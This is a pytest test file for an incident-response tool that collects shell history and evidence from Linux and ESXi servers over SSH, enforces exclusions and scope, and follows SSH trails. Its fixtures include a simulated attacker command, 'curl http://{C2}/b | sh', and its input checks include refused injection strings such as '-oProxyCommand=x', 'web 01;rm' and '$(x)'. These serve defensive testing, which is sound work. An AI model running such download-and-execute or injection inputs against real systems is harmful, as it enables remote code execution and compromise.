"""Linux and ESXi servers at the press of a button (plan, v3.4 and v3.5): what may be asked for, what is contacted, and where it goes on to."""

import getpass
import json
import os
import shutil
import subprocess
import sys
import threading
import time
from pathlib import Path

import pytest
from fastapi.testclient import TestClient
from test_console_navigation import _open, _serve, browser  # noqa: F401  (browser is a fixture)
from test_overssh import TestARealServer as _Real
from test_overssh import real
from test_servers import C2, HISTORY, LOG, server
from test_sweep import FAKE, PWSH, needs_pwsh

from afa import opening, overssh, serverruns
from afa.collecting import Refused
from afa.complete import judge
from afa.gui import create_app
from afa.investigating import Investigations, asked
from afa.serverruns import Fence, entries, run

sys.path.insert(0, str(Path(__file__).parent / "lab"))
ROOT = Path(__file__).resolve().parent.parent
WANT = {"kind": "servers", "linux": "admin@web-9", "nothing_excluded": True, "by": "A. Analyst"}
AT = {"web-9": ["10.0.0.9"], "db-7": ["10.0.0.7"], "app-5": ["10.0.0.5"], "esx-1": ["10.0.0.40"], "hmi-1": ["10.0.0.99"], "out-1": ["10.9.0.1"]}


@pytest.fixture(autouse=True)
def own_memory(tmp_path, monkeypatch):
    monkeypatch.setenv("AFA_STATE_DIR", str(tmp_path / "state"))


def fence(exclude=()):
    back = {a: [n] for n, at in AT.items() for a in at}
    return Fence(list(exclude), addresses=lambda n: AT.get(n.split(".")[0], []), names=lambda a: back.get(a, []))


def job(**more):
    return {**asked({**WANT, **more})["servers"], "exclude": more.get("excluded", [])}


def collector(said: dict, asked_for: list):
    """A stand-in for the connection: `said` is each server's shell history, or an error."""
    def collect(target, out, days, port, identity, sudo, system="linux", stop=None, memory="", packages=False):
        name = target.rpartition("@")[2]
        asked_for.append((target, port, system, sudo) + ((memory,) if memory else ()))
        if isinstance(said.get(name), Exception) or name not in said:
            raise said.get(name) or overssh.Refused("nothing was collected: the connection ended before the script began")
        if system == "esxi":
            Path(out).write_bytes(b"AFA-ESXI 1 1.0.0\nS text live:hostname\n|   Host Name: " + name.encode() + b"\nE read \nZ 1\nT\n\nAFA-END 0\n")
        else:
            shutil.move(server(Path(out).parents[2] / "made", name, said[name], LOG.replace("web-9", name) if C2 in said[name] else ""), out)
        return {"file": str(out), "sha256": "AB", "trouble": []}
    return collect


class TestTheMemoryChecks:
    def test_the_choice_reaches_linux_servers_and_never_esxi(self, tmp_path):
        seen = []
        got = run({**job(linux="admin@web-9", esxi="esx-1", server_memory="code")}, tmp_path / "servers", collect=collector({"web-9": "ls", "esx-1": ""}, seen), fence=fence(), real=lambda t, p: "")
        assert [r["state"] for r in got["servers"]] == ["done", "done"] and [x[4:] for x in seen] == [("code",), ()]
        assert job()["memory"] == "" and job(server_memory="maps")["memory"] == "maps"

    @pytest.mark.parametrize("word", ["all", "code maps", 3, ["code"], True])
    def test_nothing_else_is_taken(self, word):
        with pytest.raises(Exception, match="The memory checks: none, maps or code"):
            job(server_memory=word)


class TestWhatWasTyped:
    def test_servers_as_a_person_writes_them(self):
        rows = entries("web-01\nadmin@10.0.4.21:2222, root@[2001:db8::1]:22 # a note\n2001:db8::2\nWEB-01\nadmin@web-01.corp.example.", "linux", "ir")
        assert [(r["account"], r["host"], r["port"]) for r in rows] == [("ir", "web-01", 0), ("admin", "10.0.4.21", 2222), ("root", "2001:db8::1", 22), ("ir", "2001:db8::2", 0), ("admin", "web-01.corp.example", 0)]
        assert entries("esx-01", "esxi")[0]["account"] == "root"
        both = asked({**WANT, "linux": "admin@gate-1:2201", "esxi": "gate-1:2207"})["servers"]["rows"]              # two machines behind one address
        assert [(r["system"], r["port"]) for r in both] == [("linux", 2201), ("esxi", 2207)]

    @pytest.mark.parametrize("text", ["-oProxyCommand=x", "web 01;rm", "admin@", "10.0.0", "10.0.0.300", "10.0.0.0/24", "web-01:99999", "a@b@c", "web$(x)", "-web", "http://web-01/"])
    def test_what_cannot_be_read_starts_nothing(self, text):
        with pytest.raises(overssh.Refused):
            entries(text, "linux")

    @pytest.mark.parametrize("change,why", [({"linux": ""}, "at least one"), ({"nothing_excluded": False}, "never be touched"), ({"by": " "}, "who you are"), ({"identity": "/no/such/key"}, "no key file"), ({"esxi": "web-9"}, "both lists"),
                                            ({"onward": True}, "where the run may go on"), ({"onward": True, "server_scope": "*"}, "no name, address or network"), ({"onward": True, "server_scope": "10.0.0"}, "no name, address or network"), ({"server_days": 0}, "1 to 3,650"),
                                            ({"linux_account": "a b"}, "account name")])
    def test_what_is_refused(self, change, why):
        with pytest.raises(Refused, match=why):
            asked({**WANT, **change})

    def test_beside_windows_machines(self):
        got = asked({"kind": "investigate", "first": "servers", "linux": "web-9", "domain": "corp.example", "exclude": "hmi-*", "by": "A"})
        assert got["start"] == "servers" and got["servers"]["rows"][0]["host"] == "web-9" and not got["start_with"]
        with pytest.raises(Refused, match="to begin with"):
            asked({"kind": "investigate", "first": "servers", "domain": "corp.example", "exclude": "hmi-*", "by": "A"})
        with pytest.raises(Refused, match="An OU"):
            asked({"kind": "investigate", "first": "servers", "linux": "web-9", "domain": "corp.example", "exclude": "OU=OT,DC=corp,DC=example", "by": "A"})


class TestTheFence:
    @pytest.mark.parametrize("host,rules,left", [
        ("web-9", ["hmi-*"], False), ("hmi-1", ["hmi-*"], True), ("hmi-1.corp.example", ["hmi-1"], True), ("10.0.0.99", ["hmi-*"], True), ("10.0.0.99", ["hmi-1"], True), ("web-9", ["10.0.0.0/24"], True), ("web-9", ["10.8.0.0/16"], False),
        ("10.0.0.9", ["10.0.0.0/29"], False), ("10.0.0.9", ["10.0.0.8/30"], True), ("not-in-dns", ["10.8.0.0/16"], True), ("10.7.7.7", ["hmi-*"], True), ("anything", [], False)])
    def test_an_exclusion_always_wins(self, host, rules, left):
        assert bool(fence(rules).why_not(host)) == left

    def test_a_name_in_the_operators_own_ssh_settings_does_not_hide_a_machine(self):
        assert fence(["hmi-*"]).why_not("friendly", "hmi-1") and fence(["10.0.0.99"]).why_not("friendly", "10.0.0.99")

    def test_the_scope(self):
        f = fence()
        assert f.inside("db-7", ["10.0.0.0/24"]) and f.inside("db-7", ["db-*"]) and not f.inside("out-1", ["10.0.0.0/24", "db-*"]) and not f.inside("not-in-dns", ["10.0.0.0/24"])


class TestTheRun:
    def go(self, tmp_path, said, exclude=(), stop=None, **want):
        seen, told = [], []
        got = run({**job(**want), "exclude": list(exclude)}, tmp_path / "servers", collect=collector(said, seen), fence=fence(exclude), real=lambda t, p: "", tell=told.append, stop=stop, mine=lambda a: "10.0.0.77")
        assert json.loads((tmp_path / "servers/run.json").read_text(encoding="utf-8")) == got
        return got, [t for t, *_ in seen], told

    def test_each_one_once_and_one_that_fails_stops_nothing(self, tmp_path):
        got, seen, _ = self.go(tmp_path, {"db-7": "ls\n"}, linux="admin@web-9, db-7", esxi="esx-1", linux_account="ir")
        assert seen == ["admin@web-9", "ir@db-7", "root@esx-1"] and [r["state"] for r in got["servers"]] == ["failed", "done", "failed"]
        assert "connection ended" in got["servers"][0]["why"] and got["finished_at"]

    def test_what_is_excluded_is_not_contacted(self, tmp_path):
        got, seen, told = self.go(tmp_path, {"web-9": "ls\n"}, exclude=["hmi-*"], linux="web-9, hmi-1, 10.0.0.99")
        assert seen == ["web-9"] and [r["state"] for r in got["servers"]] == ["done", "left", "left"] and any("hmi-1: left alone" in t for t in told)

    def test_it_follows_the_trail_inside_the_scope_until_nothing_new_comes(self, tmp_path):
        """web-9 leads to db-7 and out of the scope, db-7 leads to app-5 and back. An excluded one is named and left alone."""
        said = {"web-9": HISTORY.replace("192.0.2.21", "db-7") + "ssh out-1\nssh hmi-1\n", "db-7": f"curl http://{C2}/b | sh\nssh app-5\nssh web-9\n", "app-5": "ls\nssh esx-1\n"}
        got, seen, told = self.go(tmp_path, said, exclude=["hmi-*"], onward=True, server_scope="10.0.0.0/24", linux_account="ir")
        assert seen == ["admin@web-9", "ir@db-7", "ir@app-5"]                                  # app-5 shows nothing, so its own way on is nobody's trail
        state = {r["host"]: (r["state"], r["from"]) for r in got["servers"]}
        assert state == {"web-9": ("done", ""), "db-7": ("done", "web-9"), "hmi-1": ("left", "web-9"), "app-5": ("done", "db-7")}
        assert [(x["host"], x["why"]) for x in got["further"]] == [("out-1", "it is outside the authorized scope")]

    @pytest.mark.parametrize("field, is_really", [("linux", "macos"), ("macos", "linux")])
    def test_a_mac_among_the_linux_servers_and_the_other_way_round(self, tmp_path, field, is_really):
        seen, told = [], []
        inner = collector({"db-7": "ls\n"}, seen)

        def collect(target, out, *a, system="linux", **k):
            if system != is_really:
                seen.append((target, "refused", system))
                raise overssh.OtherSystem("it is the other one", is_really)
            assert is_really == "linux" or not k.get("memory")
            return inner(target, out, *a, system=system, **k)
        got = run({**job(**{"linux": "", field: "admin@db-7", "server_memory": "maps"}), "exclude": []}, tmp_path / "servers", collect=collect, fence=fence(), real=lambda t, p: "", tell=told.append)
        row, = got["servers"]
        assert row["state"] == "done" and row["system"] == is_really and "collected as one" in row["why"] and len(seen) == 2 and any("once more" in t for t in told)

    def test_one_that_says_both_is_asked_twice_and_no_more(self, tmp_path):
        seen = []

        def collect(target, out, *a, system="linux", **k):
            seen.append(system)
            raise overssh.OtherSystem("it is the other one", "macos" if system == "linux" else "linux")
        got = run({**job(), "exclude": []}, tmp_path / "servers", collect=collect, fence=fence(), real=lambda t, p: "")
        assert seen == ["linux", "macos"] and got["servers"][0]["state"] == "failed"

    def test_the_trail_leads_to_a_mac(self, tmp_path):
        seen = []
        inner = collector({"web-9": HISTORY.replace("192.0.2.21", "db-7"), "db-7": "ls\n"}, seen)

        def collect(target, out, *a, system="linux", **k):
            if target.endswith("db-7") and system == "linux":
                raise overssh.OtherSystem("it is a Mac", "macos")
            return inner(target, out, *a, system=system, **k)
        got = run({**job(onward=True, server_scope="10.0.0.0/24", linux_account="ir"), "exclude": []}, tmp_path / "servers", collect=collect, fence=fence(), real=lambda t, p: "", mine=lambda a: "")
        assert [(r["host"], r["system"], r["state"], r["from"]) for r in got["servers"]] == [("web-9", "linux", "done", ""), ("db-7", "macos", "done", "web-9")]

    def test_the_trail_does_not_lead_back_to_this_computer(self, tmp_path):
        """AFA's own login from here is in the server's log, with the account that somebody else used too."""
        said = HISTORY.replace("ssh root@192.0.2.21\n", "ssh 10.0.0.77\nssh web-9\n")
        got, seen, _ = self.go(tmp_path, {"web-9": said}, onward=True, server_scope="10.0.0.0/24")
        assert seen == ["admin@web-9"] and not got["further"]

    def test_without_the_tick_it_goes_nowhere(self, tmp_path):
        got, seen, _ = self.go(tmp_path, {"web-9": HISTORY.replace("192.0.2.21", "db-7")})
        assert seen == ["admin@web-9"] and not got["further"]

    def test_stop(self, tmp_path):
        asked_now = iter([False, True, True])
        got, seen, _ = self.go(tmp_path, {"web-9": "ls\n", "db-7": "ls\n"}, linux="web-9, db-7", stop=lambda: next(asked_now))
        assert seen == ["web-9"] and got["servers"][1]["state"] == "left" and got["stopped"] == serverruns.STOPPED


def in_a_thread(said, seen=None):
    """The window of the run, without a window: the same main(), with the connection's stand-in."""
    class Handle:
        def __init__(self, path):
            self.t = threading.Thread(target=self.do, args=(path,), daemon=True)
            self.t.start()

        def do(self, path):
            real_run = serverruns.run
            serverruns.main(path, run_=lambda j, f, **k: real_run(j, f, collect=collector(said, seen if seen is not None else []), fence=fence(j["exclude"]), real=lambda t, p: "", **k))

        def poll(self):
            return None if self.t.is_alive() else 0
    return lambda path, elevated: Handle(path)


def wait(inv, name, limit=100):
    until = time.monotonic() + limit
    while (s := inv.state(name))["state"] in ("starting", "account", "running") and time.monotonic() < until:
        time.sleep(0.05)
    return s


class TestInTheConsole:
    def test_from_the_press_to_the_case_and_its_reports(self, tmp_path):
        said = {"web-9": HISTORY.replace("192.0.2.21", "db-7"), "db-7": "ls\n"}
        inv = Investigations(tmp_path / "out", start=in_a_thread(said), ready=lambda: "")
        s = wait(inv, inv.start(asked({**WANT, "linux": "admin@web-9, no-answer", "onward": True, "server_scope": "10.0.0.0/24", "case_id": "IR-5"}), "A. Analyst")["id"])
        assert s["state"] == "done" and s["can_open"] and s["server_count"] == 2 and [r["host"] for r in s["servers"]["rows"]] == ["web-9", "no-answer", "db-7"]
        got = inv.settle(s["id"], "A. Analyst")
        assert sorted(x["host"] for x in got["case"].campaign["servers"]) == ["db-7", "web-9"] and not got["case"].campaign["hosts"]
        home = Path(got["engagement"])
        assert home.name == "IR-5" and "web-9.afa" in (home / "evidence-register.jsonl").read_text(encoding="utf-8") and list(home.rglob("report*.docx"))
        assert not inv.settle(s["id"], "A. Analyst").get("problem")                              # opened twice, written once
        # what did not answer keeps the timeline open
        mine = [h["collection"] for h in got["case"].campaign["linux"]["hosts"]]
        answered = next(q for q in judge(got["case"], {}, inv.servers_for(mine))["questions"] if q["id"] == "answered")
        assert answered["state"] == "no" and "no-answer" in answered["because"][0]

    def test_nothing_starts_from_a_page_that_is_not_ours(self, tmp_path):
        inv = Investigations(tmp_path / "out", start=in_a_thread({}), ready=lambda: "")
        c = TestClient(create_app({"start": True, "investigations": inv}), base_url="http://127.0.0.1:8420", client=("127.0.0.1", 5000))
        assert c.post("/api/investigate", json=WANT).status_code == 403
        c.headers["X-AFA-Token"] = c.get("/api/investigate").json()["token"]
        assert c.post("/api/investigate", json={**WANT, "linux": "$(x)"}).status_code == 409
        assert c.post("/api/investigate", json=WANT).status_code == 200

    def test_into_the_engagement_that_is_open(self, tmp_path):
        from afa import engagement as eng
        home = tmp_path / "IR-7"
        eng.start(home, "IR-7")
        eng.answer(home, {"exclude": "hmi-*"}, "A")
        inv = Investigations(tmp_path / "out", start=in_a_thread({"web-9": HISTORY}), ready=lambda: "")
        c = TestClient(create_app({**opening.open_path(home), "investigations": inv}), base_url="http://127.0.0.1:8420", client=("127.0.0.1", 5000))
        c.headers["X-AFA-Token"] = c.get("/api/investigate").json()["token"]
        s = wait(inv, c.post("/api/investigate", json={**WANT, "linux": "web-9, hmi-1"}).json()["id"])
        assert [r["state"] for r in s["servers"]["rows"]] == ["done", "left"] and s["case_id"] == "IR-7"
        w = c.post(f"/api/investigate/{s['id']}/open", json={}).json()
        while (w := c.get(f"/api/work/{w['id']}").json())["state"] == "running":
            time.sleep(0.05)
        assert w["state"] == "done" and w["result"]["added"] == 1 and c.get("/api/mode").json()["servers"] == ["web-9"]
        assert "web-9.afa" in (home / "evidence-register.jsonl").read_text(encoding="utf-8")


    @pytest.mark.parametrize("width", [1280, 390])
    def test_the_page_from_the_first_field_to_the_case(self, browser, tmp_path, width):  # noqa: F811
        """A person's way: name the servers, say what must not be touched, press. It ends in the open case, on a laptop and on a phone."""
        said = {"web-9": HISTORY.replace("192.0.2.21", "db-7") + "ssh out-1\n", "db-7": "ls\n"}
        inv = Investigations(tmp_path / "out", start=in_a_thread(said), ready=lambda: "")
        srv, url = _serve({"start": True, "out": tmp_path / "out", "investigations": inv})
        shots = os.environ.get("AFA_PICTURES")
        picture = lambda n: page.screenshot(path=f"{shots}/{n}-{width}.png", full_page=True) if shots else None      # noqa: E731
        fits = lambda: max(page.evaluate("[document.documentElement.scrollWidth, innerWidth]")) <= width      # noqa: E731
        try:
            page = _open(browser, url, width, 900, phone=width < 500)
            page.click("#main >> text=Collect Linux, macOS and VMware")
            page.wait_for_selector("#au-go")
            picture("servers-form")
            page.click("#au-go")
            page.wait_for_function("document.querySelector('#au-say').innerText.includes('at least one')")
            page.fill("#au-linux", "admin@web-9\nno-answer\nhmi-1")
            page.click("#au-go")
            page.wait_for_function("document.querySelector('#au-say').innerText.includes('never be touched')")
            page.fill("#au-exclude", "hmi-*")
            page.check("#au-onward")
            page.fill("#au-sscope", "10.0.0.0/24")
            page.fill("#au-by", "A. Analyst")
            page.fill("#au-case", "IR-12")
            assert fits()
            page.click("#au-go")
            page.wait_for_selector("#complete .find", timeout=90000)                 # it opened the case by itself
            page.evaluate("show('s_srv')")
            page.wait_for_selector("#au-run [data-servers]")
            told = page.inner_text("#au-run").lower()
            assert all(x in told for x in ("web-9", "no-answer", "not collected", "hmi-1", "it is excluded", "on web-9, root went there by ssh", "out-1", "it is outside the authorized scope")), told
            assert fits()
            picture("servers-done")
            page.evaluate("show('c_overview')")
            assert "no Windows host" in page.inner_text("#main") and page.locator(".hcard").count() == 2 and fits()
            picture("servers-overview")
            page.evaluate("show('c_timeline')")
            assert page.locator(".hchip").count() == 2 and fits()
            picture("servers-timeline")
            for v in page.evaluate("Object.keys(RENDER).filter(canShow)"):
                page.evaluate("v => show(v)", v)
                page.wait_for_load_state("networkidle")
                assert fits() and len(page.inner_text("#main")) > 15, v
            assert not page.errors
        finally:
            srv.should_exit = True

    def test_servers_inside_an_investigation(self, browser, tmp_path):  # noqa: F811
        """The fields are part of the page Investigate, and what they say reaches the run."""
        jobs = []
        inv = Investigations(tmp_path / "out", start=lambda j, e: jobs.append(json.loads(Path(j).read_text(encoding="utf-8"))), ready=lambda: "")
        srv, url = _serve({"start": True, "out": tmp_path / "out", "investigations": inv})
        try:
            page = _open(browser, url, 1280, 900)
            page.click("text=Investigate from one host")
            page.wait_for_selector("#au-go")
            page.check("[name=au-first][value=servers]")                          # it opens the fields by itself
            page.fill("#au-linux", "admin@web-9")
            page.fill("#au-esxi", "esx-1")
            page.fill("#au-vcenter", "reader@vsphere.local@vc-1")
            page.fill("#au-domain", "corp.example")
            page.fill("#au-exclude", "hmi-*")
            page.fill("#au-by", "A")
            if shots := os.environ.get("AFA_PICTURES"):
                page.screenshot(path=f"{shots}/servers-investigate.png", full_page=True)
            page.click("#au-go")
            page.wait_for_selector("#au-run [data-servers]")
            assert jobs[0]["start"] == "servers" and [(r["system"], r["account"], r["host"]) for r in jobs[0]["servers"]["rows"]] == [("linux", "admin", "web-9"), ("esxi", "root", "esx-1"), ("vcenter", "reader@vsphere.local", "vc-1")] and jobs[0]["domain"] == "corp.example"
            assert "waiting" in page.inner_text("#au-run").lower() and "vCenter Server, as reader" in page.inner_text("#au-run") and not page.errors
        finally:
            srv.should_exit = True


def ssh_to_here(folder: Path, d: Path, port: int) -> str:
    """A folder with an `ssh` that knows this test's key and its server, and leads every name to it. Everything else is the real one."""
    folder.mkdir()
    (folder / "known").write_text(f"[127.0.0.1]:{port} {(d / 'host.pub').read_text()}")
    (folder / "ssh").write_text(f'#!/bin/sh\nexec {shutil.which("ssh")} -o UserKnownHostsFile={folder}/known -o HostKeyAlias=[127.0.0.1]:{port} -o IdentityFile={d}/me -o Port={port} -o HostName=127.0.0.1 -o User={getpass.getuser()} "$@"\n')
    (folder / "ssh").chmod(0o755)
    return str(folder)


@real
class TestOverARealConnection:
    server = _Real.server

    def test_the_window_of_the_run(self, server, tmp_path, monkeypatch):
        """The very command that the console starts, against a real sshd on this machine."""
        d, port = server
        monkeypatch.setenv("PATH", ssh_to_here(tmp_path / "bin", d, port) + os.pathsep + os.environ["PATH"])
        inv = Investigations(tmp_path / "out", start=lambda j, e: subprocess.Popen(serverruns.command(j), cwd=ROOT, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL), ready=lambda: "")
        s = wait(inv, inv.start(asked({**WANT, "linux": f"{getpass.getuser()}@web-9", "sudo": False, "server_days": 1}), "A. Analyst")["id"])
        assert s["state"] == "done" and s["server_count"] == 1, s
        h, = opening.read_case(inv.spec(s["id"]))["case"].campaign["linux"]["hosts"]
        assert h["live"]["processes"] > 1 and any("web-9: collected." in x for x in s["lines"])

    def test_stop_ends_the_connection(self, server, tmp_path, monkeypatch):
        """A server that hangs must not hold the run: Stop cuts the connection, and nothing goes on over there."""
        d, port = server
        monkeypatch.setenv("PATH", ssh_to_here(tmp_path / "bin", d, port) + os.pathsep + os.environ["PATH"])
        monkeypatch.setattr(overssh, "SCRIPT", tmp_path / "slow.sh")
        (tmp_path / "slow.sh").write_text(f"echo AFA-LINUX 1 1.0.0\necho $$ > {tmp_path}/pid\nsleep 300\n")
        began = time.monotonic()
        got = run({**job(linux=f"{getpass.getuser()}@web-9", sudo=False), "exclude": []}, tmp_path / "servers", stop=lambda: (tmp_path / "pid").exists() and time.monotonic() - began > 2)
        assert time.monotonic() - began < 30 and got["servers"][0]["state"] == "part" and "stopped while it ran" in got["servers"][0]["why"]
        for _ in range(100):
            if not Path(f"/proc/{(tmp_path / 'pid').read_text().strip()}").exists():
                break
            time.sleep(0.1)
        else:
            raise AssertionError("the script still runs on the server")

    @needs_pwsh
    def test_an_investigation_that_begins_with_a_linux_server(self, server, tmp_path, monkeypatch):
        """The real runner and the real loop. The server is this machine; the Windows machines are the sweep's stand-in."""
        d, port = server
        fake = tmp_path / "fake.ps1"
        fake.write_text(FAKE, encoding="utf-8")
        env = {**os.environ, "PATH": ssh_to_here(tmp_path / "bin", d, port) + os.pathsep + os.environ["PATH"], "FAKE_LOG": str(tmp_path / "log"), "FAKE_CASE": str(ROOT / "examples/sample-case"), "FAKE_FLEET": "", "FAKE_HITS": "", "FAKE_STOP": ""}
        monkeypatch.setenv("PATH", env["PATH"])
        start = lambda j, e: subprocess.Popen([PWSH, "-NoProfile", "-NonInteractive", "-File", str(ROOT / "collector/Invoke-AfaInvestigateRun.ps1"), "-Job", str(j), "-Collector", str(fake)], cwd=ROOT, env=env, stdin=subprocess.DEVNULL,  # noqa: E731
                                              stdout=(tmp_path / "said").open("wb"), stderr=subprocess.STDOUT)
        inv = Investigations(tmp_path / "out", start=start, ready=lambda: "")
        want = asked({"kind": "investigate", "first": "host", "host": "web-01", "linux": f"{getpass.getuser()}@lnx-9", "sudo": False, "server_days": 1, "scope": "web-01, db-02, dc-01, lnx-9", "exclude": "hmi-*", "by": "A", "case_id": "IR-6", "ask_account": False})
        s = wait(inv, inv.start(want, "A")["id"], 250)
        assert s["state"] == "done" and s["server_count"] == 1 and s["packages"] == 3, (tmp_path / "said").read_text()[-3000:]
        assert "lnx-9" not in (tmp_path / "log").read_text().lower()                                    # nobody knocks there with WinRM
        case = inv.settle(s["id"], "A")["case"]
        assert len(case.campaign["hosts"]) == 3 and len(case.campaign["servers"]) == 1
